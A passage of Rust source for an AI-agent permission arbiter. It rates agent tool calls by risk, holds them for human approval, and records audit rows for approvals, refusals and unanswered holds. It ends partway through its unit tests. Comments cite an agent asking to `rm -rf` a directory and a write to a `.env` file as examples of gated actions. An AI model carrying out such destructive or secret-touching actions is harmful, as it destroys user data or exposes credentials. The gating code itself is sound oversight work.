            // The first file wins a tie, and `max_by_key` keeps the last (#513).
            let file = files
                .iter()
                .rev()
                .map(|file| Subject::File {
                    kind: tool_name,
                    access: Some("write"),
                    path: Some(file),
                })
                // At one level, one a link leads out of the project (#521).
                .max_by_key(|subject| {
                    let out = matches!(subject, Subject::File { path, .. }
                        if path.is_some() && *path == leaves);
                    (rules_engine::classify_subject(subject, &ground).level, out)
                });
            // Never below what its input was rated: `{"path":"/p/.env"}` there is High, and
            // that is what asks for Touch ID.
            let rated =
                |subject: &Subject<'_>| rules_engine::classify_subject(subject, &ground).level;
            let input = rules_engine::classify(&action, cwd).level;
            subject = file.filter(|file| rated(file) >= input);
        }
        let kind = match &subject {
            Some(Subject::File { access, .. }) if *access != Some("read") => ActionKind::FileWrite,
            Some(Subject::Network { .. }) => ActionKind::NetworkRequest,
            Some(_) => ActionKind::ToolCall,
            None => match tool_name {
                name if is_shell_tool(name) => ActionKind::Command,
                "Write" | "Edit" | "MultiEdit" | "NotebookEdit" => ActionKind::FileWrite,
                "WebFetch" | "WebSearch" => ActionKind::NetworkRequest,
                _ => ActionKind::ToolCall,
            },
        };
        // Whether a Slack post may carry `action` as the command, when the switch is on.
        let command_text = crate::connect::is_command_text(&kind);

        // The runtime that asked, not whichever one was written down first. This is
        // the name the approval sheet shows under "Who requested this" and the agent
        // an audit row is attributed to, and one arbiter serves every adapter — a
        // Gemini session asking to `rm -rf` a directory must not be presented to the
        // user as Claude Code asking.
        // On its own, because counting takes this lock to write.
        let (level, role) = self
            .terms
            .read()
            .threads
            .get(thread_id)
            .map(|launched| (launched.level, launched.role.clone()))
            .unwrap_or_default();
        // Before the publish guard and the rules, which are never asked: nothing they answer
        // re-admits a kind the Role lacks.
        let refused_by_role = role.and_then(|role| role.refuses(runtime_id, tool_name));
        let terms = rules_engine::Terms {
            level,
            limit: (self.limit)(thread_id),
            fetches: runtime_id == agent_runtime::claude::RUNTIME_ID
                && matches!(tool_name, "WebFetch" | "WebSearch"),
            reads: match &subject {
                Some(subject) => matches!(
                    subject,
                    Subject::File {
                        access: Some("read"),
                        ..
                    }
                ),
                None => {
                    runtime_id == agent_runtime::claude::RUNTIME_ID
                        && CLAUDE_TOOLS_THAT_READ.contains(&tool_name)
                }
            },
        };
        // The file a grant is then about, as its rendering above is shortened against `cwd` or
        // leaves the path out. An empty one is a file that could not be told, offered Once only.
        let claude = runtime_id == agent_runtime::claude::RUNTIME_ID;
        let file = match &subject {
            // Without a path these search the cwd (#606), and a grant stays the directory's
            // when the pattern decided the rating (#521).
            _ if claude && matches!(tool_name, "Grep" | "Glob" | "LS") => {
                Some(input.get("path").and_then(|v| v.as_str()).unwrap_or("."))
            }
            Some(Subject::File { path, .. }) => Some(path.unwrap_or("")),
            _ if claude && CLAUDE_FILE_WRITES.contains(&tool_name) => named_file(input),
            _ if tool_name == "fs/write_text_file" => {
                Some(input.get("path").and_then(|v| v.as_str()).unwrap_or(""))
            }
            _ => None,
        };
        let mut ctx = ActionContext::agent(runtime_id, cwd, thread_id.clone(), true, terms)
            .standing_in(
                ground.worktree_root.clone(),
                ground.project_root.clone(),
                ground.home.clone(),
            )
            .naming_file(file);
        ctx.ground.repository = ground.repository.clone();
        ctx.ground.notes = ground.notes.clone();

        // Every row below is queued and none is written here. The recorder keeps the order,
        // so this one goes ahead of the evaluation: the request can be answered from inside
        // it, and the answer's row must come after.
        // Each row carries the host's call id, so the Block the call becomes finds this
        // decision and never another call's with the same text (#303).
        let call = call_id.map(String::from);
        let requested = AuditRecord {
            call_id: call.clone(),
            ..audit_row(Some(thread_id), runtime_id, &action, "requested", None)
        };
        self.recorder.queue(move |rows| rows.audit(requested));

        // An answer as `tervin` records one, for each of the ways this can end.
        let decided = |verdict| AuditRecord {
            call_id: call.clone(),
            ..audit_row(Some(thread_id), "tervin", &action, "decided", Some(verdict))
        };
        // The ledger's half of a refusal. A record only of what executed would be a record
        // with the refusals edited out, and "an agent asked to do this and was told no" is
        // exactly what somebody opens the ledger to find.
        let refuse = |row: AuditRecord, gate| {
            let (thread_id, runtime_id) = (thread_id.clone(), runtime_id.to_string());
            let ground = ground.clone();
            self.recorder.queue(move |rows| {
                let action = row.action.clone();
                let audit = rows.record(row).ok();
                record_refusal(
                    rows,
                    audit.as_deref(),
                    &thread_id,
                    &runtime_id,
                    &action,
                    &ground,
                    gate,
                    command_text,
                );
            });
        };
        // Passing a refusal on does not prove the runtime stopped the call (#651), and an
        // unanswered hold is told to the runtime as one (#660).
        // The denial's audit row, set by the job that writes it, which the recorder runs before the
        // one that writes the refusal.
        let denied = Arc::new(std::sync::OnceLock::<String>::new());
        let refuse_once_delivered = |delivered: tokio::sync::oneshot::Receiver<Delivery>,
                                     gate: Gate| {
            let (thread_id, runtime_id) = (thread_id.clone(), runtime_id.to_string());
            let (ground, action, call) = (ground.clone(), action.clone(), call.clone());
            let denied = Arc::clone(&denied);
            // Counted from now, so a quit waits for the row this report decides.
            let promised = self.recorder.promise();
            tokio::spawn(async move {
                let delivery = delivered.await.unwrap_or(Delivery::Unheard);
                promised.queue(move |rows| {
                    let audit = |word, detail: &str| {
                        rows.audit(AuditRecord {
                            detail: Some(detail.to_string()),
                            // So the call's own result is read against it (#303).
                            call_id: call.clone(),
                            ..audit_row(Some(&thread_id), "tervin", &action, "decided", Some(word))
                        });
                    };
                    match delivery {
                        Delivery::Stopped => record_refusal(
                            rows,
                            denied.get().map(String::as_str),
                            &thread_id,
                            &runtime_id,
                            &action,
                            &ground,
                            gate,
                            command_text,
                        ),
                        Delivery::PassedOn => audit(DELIVERED, DELIVERED_REFUSAL),
                        Delivery::Unheard => audit(UNDELIVERED, UNDELIVERED_REFUSAL),
                    }
                });
            });
        };

        // A rule's refusal of an approval, whose row its resolver wrote (#918): named as the
        // refusal's row is, by a job behind the one that wrote it.
        let refused_on_approval =
            |row: Arc<std::sync::OnceLock<String>>,
             delivered: tokio::sync::oneshot::Receiver<Delivery>| {
                let denied = Arc::clone(&denied);
                self.recorder.queue(move |_| {
                    if let Some(id) = row.get() {
                        let _ = denied.set(id.clone());
                    }
                });
                refuse_once_delivered(delivered, Gate::EnforcedDeny);
            };

        // An approval for an adapter that reports delivery is settled on its report: a grant
        // goes in force only once the agent heard it, and `undelivered` follows `approved`
        // otherwise (#500, #687).
        // Not a promise: a Block's wait for the recorder to settle would wait out a client that
        // never says, and lose its Run. A quit writes what is still owed (#688).
        let reports = delivered.is_some();
        let settle_on_report = |id: RequestId, delivered: DeliveryReceiver| {
            if !self.holds.await_report(&id, delivered) {
                return;
            }
            let (holds, rules, recorder) = (
                Arc::clone(&self.holds),
                Arc::clone(&self.rules),
                Arc::clone(&self.recorder),
            );
            tokio::spawn(async move {
                holds.settle_on_report(&id, &rules, &recorder).await;
            });
        };

        let mut woken = None;
        // One moment, so what an answer is measured against is what this stops waiting at.
        let mut until = None;
        // Before anything can answer it. macOS can deliver a banner's answer on another
        // thread the instant it is posted, and a person with the approval sheet already open
        // can press sooner than that: either would reach `resolve_request`, find nothing
        // waiting, and leave the agent to wait out its hold for an answer already given.
        let mut held = |request: &mut rules_engine::ApprovalRequest| {
            until = wait.and_then(|budget| asked.checked_add(budget));
            woken = Some(self.holds.hold(request.id.clone(), until));
            if let Some(call) = call_id {
                self.holds.note_call(&request.id, call);
                request.call_id = Some(call.to_string());
            }
            if let Some(said) = unconfirmed {
                request.unconfirmed = true;
                request.risk.enforceable = false;
                request.risk.reasons.extend(said.notes.iter().cloned());
                // The last word on the rating, and before anybody can answer it.
                (said.rated)(&request.risk);
            }
            if runtime_id == agent_runtime::muse::RUNTIME_ID {
                request.stages = agent_runtime::muse::protocol::stages(input);
            }
            if reports {
                self.holds.note_reports(&request.id);
            }
            // With the hold, so a window that draws the request can already ask about it, and
            // only for one that is held.
            if let Some(edit) = crate::impact::Edit::of(tool_name, input, cwd) {
                let asked = (Arc::new(edit), request.thread_id.clone());
                self.holds.note_edit(&request.id, asked);
            }
            // So the surfaces that list the request can tell a person whether an answer
            // will still reach the agent. An inbox row that offered Approve on a hook
            // request whose five seconds had passed would be the untruth `Unanswered` was
            // added to end, arriving one layer up.
            request.holds_until = wait.and_then(|budget| {
                let budget = jiff::SignedDuration::try_from(budget).ok()?;
                Some(asked_at + budget)
            });
            let row = AuditRecord {
                risk: serde_json::to_string(&request.risk).ok(),
                detail: Some(format!("Held for a person: {}", request.reason)),
                ..decided("held")
            };
            self.recorder.queue(move |rows| rows.audit(row));
        };
        // Spec 022 FR-001: before a person is asked, so nobody approves what circuit-breaker
        // refuses. Its permit approves nothing.
        let stopped = if refused_by_role.is_none() {
            let asks = crate::circuit_breaker::asks(
                runtime_id,
                kind,
                tool_name,
                command
                    .or_else(|| input.get("command").and_then(serde_json::Value::as_str))
                    .unwrap_or(&action),
                file.filter(|file| !file.is_empty())
                    .map(|file| Path::new(cwd).join(file))
                    .as_deref(),
            );
            let left = wait.map(|w| w.saturating_sub(asked.elapsed()));
            self.ask_breaker(thread_id, cwd, asks, left).await
        } else {
            None
        };
        // Spec 026 FR-002: publish-guard reads what a publish or a commit would carry before the
        // rules do, so its refusal opens no sheet. A clean scan approves nothing.
        let scanned = if refused_by_role.is_none()
            && stopped.is_none()
            && crate::publish_guard::scans(&action)
        {
            let (name, shown) = match command {
                Some(command) => (
                    "Bash".to_string(),
                    serde_json::json!({ "command": command }),
                ),
                None => (tool_name.to_string(), input.clone()),
            };
            // What is left of the hold, which the rules' own hold below is counted against too,
            // as are finding the plugin and waiting for a thread to look for it on.
            let left = wait.map_or(crate::publish_guard::BUDGET, |w| {
                w.saturating_sub(asked.elapsed())
            });
            let deadline = std::time::Instant::now() + left.min(crate::publish_guard::BUDGET);
            let (find, cwd) = (Arc::clone(&self.publish_guard), cwd.to_string());
            tokio::task::spawn_blocking(move || {
                let budget = deadline.saturating_duration_since(std::time::Instant::now());
                find().map_or(Ok(None), |guard| guard.check(&name, &shown, &cwd, budget))
            })
            .await
            .unwrap_or_else(|_| {
                Err(crate::publish_guard::Refusal {
                    reason: crate::publish_guard::UNREADABLE.to_string(),
                    authority: "tervin".to_string(),
                })
            })
        } else {
            Ok(None)
        };
        let noted = scanned.as_ref().ok().cloned().flatten();
        let scanned = stopped.or(scanned.err());
        let refused_by = scanned.as_ref().map(|refused| refused.authority.clone());
        let decision = match scanned {
            _ if refused_by_role.is_some() => Decision::Deny {
                reason: refused_by_role
                    .as_ref()
                    .map(|r| r.reason.clone())
                    .unwrap_or_default(),
                matched_rule: None,
            },
            Some(refused) => Decision::Deny {
                reason: refused.reason,
                matched_rule: None,
            },
            None => self.rules.evaluate_waiting(
                &action,
                kind,
                subject.as_ref(),
                &ctx,
                answering,
                |request| {
                    request.scan_notice = noted;
                    held(request);
                },
            ),
        };

        let decision = match decision {
            Decision::Allow { reason, .. } => {
                let row = AuditRecord {
                    detail: Some(reason),
                    ..decided("allowed")
                };
                let given_up = Arc::new(std::sync::atomic::AtomicBool::new(false));
                let late = Arc::clone(&given_up);
                let attempt = self.recorder.attempted(move |rows| {
                    // Nobody is waiting for it, and the refusal's own row is behind it.
                    if late.load(std::sync::atomic::Ordering::Acquire) {
                        return Err(crate::recorder::NOT_RECORDED_IN_TIME.to_string());
                    }
                    rows.record(row)
                });
                // Inside the hold: a hook that expires unanswered leaves the call to the agent's
                // own checks, and SQLite alone can take longer than an older one is held (#836).
                // The clock is read again because a row written as the hold ends wins the timeout.
                let recorded = match wait {
                    Some(hold) => {
                        tokio::time::timeout(hold.saturating_sub(asked.elapsed()), attempt)
                            .await
                            .ok()
                            .filter(|_| asked.elapsed() < hold)
                    }
                    None => Some(attempt.await),
                };
                match recorded {
                    Some(Some(Ok(_))) => return ArbiterDecision::Allow,
                    // Nobody decided this but Tervin, so it is not done unrecorded (#587), and a
                    // recording that panicked is answered rather than left hanging (#502).
                    Some(Some(Err(why))) => {
                        return ArbiterDecision::Deny {
                            reason: format!("{} ({why})", crate::recorder::NOT_RECORDED),
                            role: None,
                        }
                    }
                    Some(None) => {
                        return ArbiterDecision::Deny {
                            reason: crate::recorder::NOT_RECORDED.to_string(),
                            role: None,
                        }
                    }
                    // Refused as a rule's refusal is, with its row, its delivery and its Run. An
                    // "allowed" row SQLite was already writing may land first; this one is after.
                    None => {
                        given_up.store(true, std::sync::atomic::Ordering::Release);
                        Decision::Deny {
                            reason: crate::recorder::NOT_RECORDED_IN_TIME.to_string(),
                            matched_rule: None,
                        }
                    }
                }
            }
            decision => decision,
        };

        match decision {
            // Answered above.
            Decision::Allow { .. } => ArbiterDecision::Allow,
            Decision::Deny { reason, .. } => {
                let mut row = AuditRecord {
                    detail: Some(reason.clone()),
                    ..decided("denied")
                };
                // The report's first line, as spec 026 has it; the agent is told all of it.
                if let Some(refused) = &refused_by_role {
                    row.actor = ROLE_TOOLS.to_string();
                    row.detail = Some(refused.detail.clone());
                } else if refused_by.is_some() {
                    if refused_by.as_deref() == Some(crate::circuit_breaker::NAME) {
                        row.actor = crate::circuit_breaker::NAME.to_string();
                    }
                    row.authority = refused_by;
                    row.detail = reason.lines().next().map(str::to_string);
                }
                match delivered {
                    Some(delivered) => {
                        let denied = Arc::clone(&denied);
                        self.recorder.queue(move |rows| {
                            if let Ok(id) = rows.record(row) {
                                let _ = denied.set(id);
                            }
                        });
                        refuse_once_delivered(delivered, Gate::EnforcedDeny);
                    }
                    None => refuse(row, Gate::EnforcedDeny),
                }
                ArbiterDecision::Deny {
                    reason,
                    role: refused_by_role.map(|refused| refused.role),
                }
            }
            // The action needs a human, and the agent waits for one.
            //
            // **This used to refuse and move on**, which is the bug the `Unanswered`
            // variant was added to end: the request stayed in the pending set looking
            // answerable while the agent it belonged to had already been told no. Now
            // the attempt is held open for as long as the caller said it could be, and
            // an answer that arrives inside that window is the answer the runtime gets.
            Decision::RequireApproval { request } => {
                // A limit raised after it was read above, and before this was held, found
                // nothing to put to the rules again.
                if request.limit.is_some()
                    && (self.limit)(thread_id).is_none()
                    && self.rules.withdraw(&request.id)
                {
                    self.holds.release(&request.id, HeldAnswer::AskAgain);
                }
                // Here and not from each adapter's `permission.requested`: Claude Code sends none
                // while it is held, and the others send theirs before the request is listed.
                if let Some(tell) = self.holds.tell.get() {
                    tell();
                }
                // The one notification that is a question. An agent stopped waiting on
                // a person is the product's central object, and until slice 18.1c it
                // was visible only while Tervin was on screen — the case a permission
                // request is least likely to be in.
                //
                // No focus check, unlike a long command: whether a banner is presented
                // while Tervin is frontmost is macOS's own decision, and the sheet is
                // already up in that case. Posted from here rather than from the two
                // other routes into the pending set on purpose, and the capability row
                // says so: a command the user typed and a trigger's held command are
                // both answered in a window that is already open.
                //
                // Through the recorder, because the preference is a read of the database,
                // and looked up first: the agent may have gone by the time it is read.
                let (rules, holds) = (Arc::clone(&self.rules), Arc::clone(&self.holds));
                let asked = request.clone();
                self.recorder.queue(move |rows| {
                    use crate::macos::notify;
                    let due = banner_due(&rules, &holds, &asked.id);
                    let prefs = notification_prefs_in(&rows.store);
                    if notify::should_notify_approval(prefs) && due {
                        crate::notices::deliver(
                            crate::notices::Kind::Approval,
                            &prefs,
                            &notify::approval::banner(&asked),
                            &crate::past_notices::Source::request(&asked),
                        );
                    }
                    // Slack has its own cell, read inside; a request answered already
                    // is not announced anywhere.
                    if due {
                        let (rules, holds, id) = (rules.clone(), holds.clone(), asked.id.clone());
                        crate::connect::notify_while(
                            crate::connect::Event::Approval,
                            &crate::past_notices::Source::request(&asked),
                            crate::connect::Context {
                                thread_id: asked.thread_id.as_ref().map(|t| t.as_str().to_string()),
                                deadline_kind: Some(if asked.interceptable {
                                    "waits for your answer".to_string()
                                } else {
                                    "already ran; Tervin could not stop it".to_string()
                                }),
                                command: crate::connect::is_command_text(&asked.kind)
                                    .then(|| asked.action.clone()),
                                ..Default::default()
                            },
                            // Asked again just before the post: an answer may have come.
                            move || banner_due(&rules, &holds, &id),
                        );
                    }
                });

                // Now wait for a person, for exactly as long as the caller said it could
                // be held. `None` is not a bug and is the strongest gate Tervin has: an
                // ACP agent blocked on `session/request_permission` is genuinely stopped,
                // and a person may go and read the diff before answering.
                //
                // The caller can stop waiting first: a hook whose process went away drops this
                // future (#610). What the end of the hold does is then done here, so a Thread
                // held at its limit is still paused and the record says nobody answered. Unless
                // a denial was sent first: that is the person's, and its delivery is reported as
                // one this read would have been (#650).
                let refuse_late = &refuse_once_delivered;
                let refused_late = &refused_on_approval;
                let mut gone = Waiting {
                    woken,
                    delivered,
                    gone: Some({
                        let (holds, pause, recorder, rules) = (
                            Arc::clone(&self.holds),
                            Arc::clone(&self.pause),
                            Arc::clone(&self.recorder),
                            Arc::clone(&self.rules),
                        );
                        let unheard = AuditRecord {
                            detail: Some(UNDELIVERED_APPROVAL.to_string()),
                            ..decided(UNDELIVERED)
                        };
                        let (id, limited) = (request.id.clone(), request.limit.is_some());
                        let withdrawable = unconfirmed.is_some();
                        let (thread, runtime, ground) =
                            (thread_id.clone(), runtime_id.to_string(), ground.clone());
                        let row = AuditRecord {
                            risk: serde_json::to_string(&request.risk).ok(),
                            detail: Some(format!(
                                "Held for a person by Tervin Rules: {}. The agent stopped waiting \
                             before anyone answered, so nothing was decided.",
                                request.reason
                            )),
                            ..decided("unanswered")
                        };
                        let left = AuditRecord {
                            detail: Some(LEFT_WAITING_DETAIL.to_string()),
                            ..decided(LEFT_WAITING)
                        };
                        move |woken: Option<HeldReceiver>, delivered: Option<DeliveryReceiver>| {
                            // After this no answer is sent, so one sent before it is in `woken`.
                            holds.stop_waiting(&id);
                            if withdrawable {
                                // An agent may take back one question of many in a session that
                                // goes on, so one that stayed would be asked for ever.
                                rules.withdraw(&id);
                                if let Some(tell) = holds.tell.get() {
                                    tell();
                                }
                            } else {
                                rules.let_go(&id);
                            }
                            withdraw_banner(&recorder, &id, crate::macos::notify::withdraw_held);
                            let answer = woken.and_then(|mut woken| woken.try_recv().ok());
                            match answer {
                                Some(HeldAnswer::Denied { .. }) => {
                                    if let Some(delivered) = delivered {
                                        refuse_late(delivered, Gate::EnforcedDeny);
                                    }
                                    return;
                                }
                                Some(HeldAnswer::Refused { row, .. }) => {
                                    if let Some(delivered) = delivered {
                                        refused_late(row, delivered);
                                    }
                                    return;
                                }
                                // Recorded by `resolve_request` before it was sent, and the
                                // person was told it stood (#660); with the wait dropped,
                                // nothing wrote it to the agent (#500).
                                // An adapter that reports settles what the approval owes; for
                                // one that does not, this is the only word on it.
                                Some(HeldAnswer::Approved) => {
                                    if reports {
                                        holds.unheard(&id, &recorder);
                                    } else {
                                        recorder.queue(move |rows| rows.audit(unheard));
                                    }
                                    return;
                                }
                                _ => {}
                            }
                            // Tervin is closing and the agent is not: it still waits, and is asked
                            // about again. Nothing was refused, so no Run says so (#911).
                            let mut gates = holds.gates.lock();
                            if let Some(gate) = gates.get_mut(&thread).filter(|g| g.leaving) {
                                recorder.queue(move |rows| rows.audit(left));
                                let recorder = Arc::clone(&recorder);
                                gate.left.push(Box::new(move || {
                                    recorder.queue(move |rows| {
                                        let action = row.action.clone();
                                        rows.audit(row);
                                        let gate = Gate::EnforcedUnanswered;
                                        record_refusal(
                                            rows,
                                            None,
                                            &thread,
                                            &runtime,
                                            &action,
                                            &ground,
                                            gate,
                                            command_text,
                                        );
                                    });
                                }));
                                return;
                            }
                            drop(gates);
                            if limited {
                                pause(&thread);
                            }
                            if let Some(delivered) = delivered {
                                recorder.queue(move |rows| rows.audit(row));
                                refuse_late(delivered, Gate::EnforcedUnanswered);
                                return;
                            }
                            recorder.queue(move |rows| {
                                let action = row.action.clone();
                                rows.audit(row);
                                let gate = Gate::EnforcedUnanswered;
                                record_refusal(
                                    rows,
                                    None,
                                    &thread,
                                    &runtime,
                                    &action,
                                    &ground,
                                    gate,
                                    command_text,
                                );
                            });
                        }
                    }),
                };
                // The receiver's own error is the sender dropped without a value, which
                // `Holds` does with an approval that came too late: no answer.
                let answer = match (gone.woken.as_mut(), until) {
                    (None, _) => None,
                    (Some(woken), None) => woken.await.ok(),
                    (Some(woken), Some(until)) => {
                        match tokio::time::timeout_at(until, &mut *woken).await {
                            Ok(answer) => answer.ok(),
                            // One moment with the answer (#498): an answer sent before this
                            // took the hold back is in the receiver, and none is sent after.
                            Err(_) if self.holds.stop_waiting(&request.id) => None,
                            Err(_) => woken.try_recv().ok(),
                        }
                    }
                };
                gone.gone = None;
                let delivered = gone.delivered.take();

                match answer {
                    // Sent only after its row was attempted: see `resolve_request`.
                    Some(HeldAnswer::Approved) => {
                        if let Some(delivered) = delivered {
                            settle_on_report(request.id.clone(), delivered);
                        }
                        ArbiterDecision::Allow
                    }
                    // The decision's own row is its decider's; the Run waits for the adapter's
                    // report, and an adapter that gives none leaves none (#210).
                    Some(HeldAnswer::Denied { reason }) => {
                        if let Some(delivered) = delivered {
                            refuse_once_delivered(delivered, Gate::EnforcedDeny);
                        }
                        ArbiterDecision::Deny { reason, role: None }
                    }
                    // In the ledger as any rule's refusal is, whoever reports delivery.
                    Some(HeldAnswer::Refused { reason, row }) => {
                        match delivered {
                            Some(delivered) => refused_on_approval(row, delivered),
                            None => {
                                let (thread_id, runtime_id) =
                                    (thread_id.clone(), runtime_id.to_string());
                                let (ground, action) = (ground.clone(), action.clone());
                                self.recorder.queue(move |rows| {
                                    record_refusal(
                                        rows,
                                        row.get().map(String::as_str),
                                        &thread_id,
                                        &runtime_id,
                                        &action,
                                        &ground,
                                        Gate::EnforcedDeny,
                                        command_text,
                                    );
                                });
                            }
                        }
                        ArbiterDecision::Deny { reason, role: None }
                    }
                    // From the top, so a raised limit answers nothing the rules would ask.
                    Some(HeldAnswer::AskAgain) => {
                        let left = until.map(|until| {
                            until.saturating_duration_since(tokio::time::Instant::now())
                        });
                        let again = ArbiterRequest {
                            thread_id,
                            runtime_id,
                            tool_name,
                            input,
                            files,
                            cwd,
                            wait: left.or(wait),
                            answering,
                            call_id,
                        };
                        Box::pin(self.decide_with(again, delivered, unconfirmed)).await
                    }
                    None => {
                        // Stop waiting, so a later answer is told it went unheard.
                        self.holds.stop_waiting(&request.id);
                        // Held for quiet hours, it would ask in the morning for nobody.
                        withdraw_banner(
                            &self.recorder,
                            &request.id,
                            crate::macos::notify::withdraw_held,
                        );
                        if request.limit.is_some() {
                            (self.pause)(thread_id);
                        }
                        // Written here rather than beside the hold, because it is a
                        // sentence about what did *not* happen and it has to be true at
                        // the moment it is said: the request is still pending, so
                        // "answer it and retry" is an instruction that will work.
                        // An answer that took the request while its row waited on the
                        // database left nothing to answer again (#501).
                        let reason = if self.rules.is_pending(&request.id) {
                            format!(
                                "Held for a person by Tervin Rules: {}. Nobody \
                                 answered before this attempt had to be let go, so nothing \
                                 was decided: the request is still waiting in Tervin.",
                                request.reason
                            )
                        } else {
                            format!(
                                "Held for a person by Tervin Rules: {}. An answer came too \
                                 late to reach this attempt, which had to be let go, and the \
                                 request is no longer waiting in Tervin.",
                                request.reason
                            )
                        };
                        // A row of its own, and not `denied`. Nobody decided this: the
                        // request is still pending and can still be answered, and what
                        // ran out was Tervin's ability to make that answer matter to this
                        // attempt. An audit log that recorded a refusal here would be
                        // attributing a decision to a person who never took one, and so
                        // would a ledger row saying `EnforcedDeny`.
                        let row = AuditRecord {
                            risk: serde_json::to_string(&request.risk).ok(),
                            detail: Some(reason.clone()),
                            ..decided("unanswered")
                        };
                        // Its adapter refuses the call, and only a known stop is sealed (#660).
                        match delivered {
                            Some(delivered) => {
                                self.recorder.queue(move |rows| rows.audit(row));
                                refuse_once_delivered(delivered, Gate::EnforcedUnanswered);
                            }
                            None => refuse(row, Gate::EnforcedUnanswered),
                        }
                        ArbiterDecision::Unanswered { reason }
                    }
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use agent_runtime::runtime::PermissionArbiter;
    use tervin_core::RiskLevel;

    fn thread_form() -> FormRequest {
        FormRequest {
            thread_id: ThreadId::new(),
            form_id: "one".into(),
            server: "docs".into(),
            message: "Which mode?".into(),
            fields: vec![FormField {
                name: "mode".into(),
                label: None,
                kind: agent_runtime::runtime::FormFieldKind::OneOf {
                    options: vec!["fast".into(), "full".into()],
                },
                required: false,
            }],
        }
    }

    #[tokio::test]
    async fn a_thread_form_accepts_only_one_answer_that_fits_what_was_shown() {
        use serde_json::json;
        let forms = Arc::new(ThreadForms::default());
        assert!(matches!(
            forms.ask(thread_form()).await,
            FormReply::Declined
        ));
        let window = Arc::downgrade(&forms);
        forms.show_with(Box::new(move |request| {
            let forms = window.upgrade().unwrap();
            let id = &request.form_id;
            let answer = |values| {
                serde_json::from_value(json!({"state":"answered","values":values})).unwrap()
            };
            assert!(forms.answer("other", FormReply::Cancelled).is_err());
            for values in [
                json!({"other":"fast"}),
                json!({"mode":1}),
                json!({"mode":"slow"}),
            ] {
                assert!(forms.answer(id, answer(values)).is_err());
            }
            forms.answer(id, answer(json!({"mode":"full"}))).unwrap();
            assert!(forms.answer(id, FormReply::Declined).is_err());
            Some(Box::new(|| panic!("The window already closed the form.")))
        }));
        let reply = forms.ask(thread_form()).await;
        assert!(matches!(reply, FormReply::Answered(values) if values["mode"] == "full"));
        assert!(forms.waiting.lock().is_empty());
    }

    #[tokio::test]
    async fn expiry_and_stop_both_withdraw_the_thread_form_and_forget_its_waiter() {
        let forms = ThreadForms::default();
        let dismissed = Arc::new(AtomicUsize::new(0));
        let count = dismissed.clone();
        forms.show_with(Box::new(move |_| {
            let count = count.clone();
            Some(Box::new(move || {
                count.fetch_add(1, Ordering::Relaxed);
            }))
        }));
        let expired = forms
            .ask_until(thread_form(), tokio::time::Instant::now())
            .await;
        assert!(matches!(expired, FormReply::Cancelled));
        assert!(forms.waiting.lock().is_empty());

        // As in the adapter, Stop wins the select and drops the open question.
        tokio::select! {
            biased;
            _ = forms.ask(thread_form()) => panic!("Nobody answered the form."),
            () = std::future::ready(()) => {}
        }
        assert!(forms.waiting.lock().is_empty());
        assert!(forms.answer("one", FormReply::Declined).is_err());
        assert_eq!(dismissed.load(Ordering::Relaxed), 2);
    }

    /// The arbiter as the application wires it: the real rules engine, the default
    /// rule set, and a real database for the audit rows.
    ///
    /// The directory is kept alongside the arbiter because `TempDir` deletes the
    /// directory when it drops, and an audit write into a deleted database would
    /// make every decision look the same as a failed one.
    fn arbiter() -> (TervinArbiter, tempfile::TempDir) {
        let dir = tempfile::tempdir().unwrap();
        let store = Store::open(&dir.path().join("workspace.sqlite3")).unwrap();
        let rules = RulesEngine::new();
        for rule in rules_engine::default_rules() {
            rules.add_rule(rule);
        }
        (
            TervinArbiter {
                rules: Arc::new(rules),
                recorder: Arc::new(Recorder::new(Arc::new(store)).unwrap()),
                holds: Arc::default(),
                terms: Arc::default(),
                limit: Arc::new(|_| None),
                pause: Arc::new(|_| ()),
                // A fixed project with no worktree, which is what a Thread that was not
                // given one of its own actually has. Written out rather than defaulted so
                // the blast radius in these tests is placed against something real.
                ground: Arc::new(|_, cwd| rules_engine::Ground {
                    cwd: cwd.to_string(),
                    worktree_root: None,
                    project_root: Some("/tmp".to_string()),
                    home: Some("/Users/nobody".to_string()),
                    ..Default::default()
                }),
                publish_guard: Arc::new(|| None),
                breaker: Arc::new(|| Err("no `cb` in this test".to_string())),
                started_in: Arc::new(|_| None),
                notes: RwLock::default(),
            },
            dir,
        )
    }

    /// Long enough that a same-process answer always wins the race, short enough that a
    /// test with nobody to answer finishes.
    ///
    /// Fifty milliseconds against the three and a half seconds a real Claude Code hook
    /// gets. The number is not the product's; it exists so that "nobody answered" is a
    /// fast test rather than a slow one, and every case that *does* answer does so from
    /// a task that is already running.
    const A_MOMENT: std::time::Duration = std::time::Duration::from_millis(50);

    /// A request as an adapter builds one, with the fields a test does not care
    /// about filled in. Keeps a six-field struct literal out of every case.
    fn ask<'a>(
        thread_id: &'a ThreadId,
        tool_name: &'a str,
        input: &'a serde_json::Value,
    ) -> ArbiterRequest<'a> {
        ArbiterRequest {
            thread_id,
            runtime_id: "gemini-acp",
            tool_name,
            input,
            files: &[],
            cwd: "/tmp",
            // A budget rather than `None`, which is what the real ACP adapter passes:
            // with no budget and nobody to answer, every held case in this module would
            // hang instead of failing. The cases that are *about* holding say so by
            // answering from a task of their own.
            wait: Some(A_MOMENT),
            answering: tervin_core::Answering::Policy,
            call_id: None,
        }
    }

    /// What the arbiter said of one request, from each runtime's own name for a tool.
    async fn answered(arbiter: &TervinArbiter, request: ArbiterRequest<'_>) -> &'static str {
        match arbiter.decide(request).await {
            ArbiterDecision::Allow => "ran",
            ArbiterDecision::Deny { .. } => "denied",
            ArbiterDecision::Unanswered { .. } => "held",
        }
    }

    #[tokio::test]
    async fn a_limit_raised_as_a_request_is_being_held_does_not_leave_it_held() {
        let (mut arbiter, _dir) = arbiter();
        // Reached at the first look, raised by the second, with nothing yet to take back.
        let looks = std::sync::atomic::AtomicUsize::new(0);
        arbiter.limit = Arc::new(move |_| {
            (looks.fetch_add(1, std::sync::atomic::Ordering::SeqCst) == 0).then(|| {
                rules_engine::LimitReached {
                    task_id: "task_1".into(),
                    used: 12,
                    limit: 10,
                }
            })
        });
        let (thread, input) = (ThreadId::new(), serde_json::json!({"command": "ls"}));
        let asked = ask(&thread, "execute", &input);
        assert_eq!(answered(&arbiter, asked).await, "ran");
        assert_eq!(arbiter.rules.pending_count(), 0);
    }

    #[tokio::test]
    async fn a_thread_is_held_to_the_level_its_role_was_launched_with_whatever_agent_asks() {
        use tervin_core::PermissionLevel::{AsRules, Ask, Plan};
        let (arbiter, _dir) = arbiter();
        let asked = [
            // Runtime, tool, input, then what each level makes of it.
            (
                "claude-code",
                "Read",
                serde_json::json!({"file_path": "/tmp/a"}),
                ["ran", "ran", "ran"],
            ),
            (
                "claude-code",
                "Bash",
                serde_json::json!({"command": "ls -la"}),
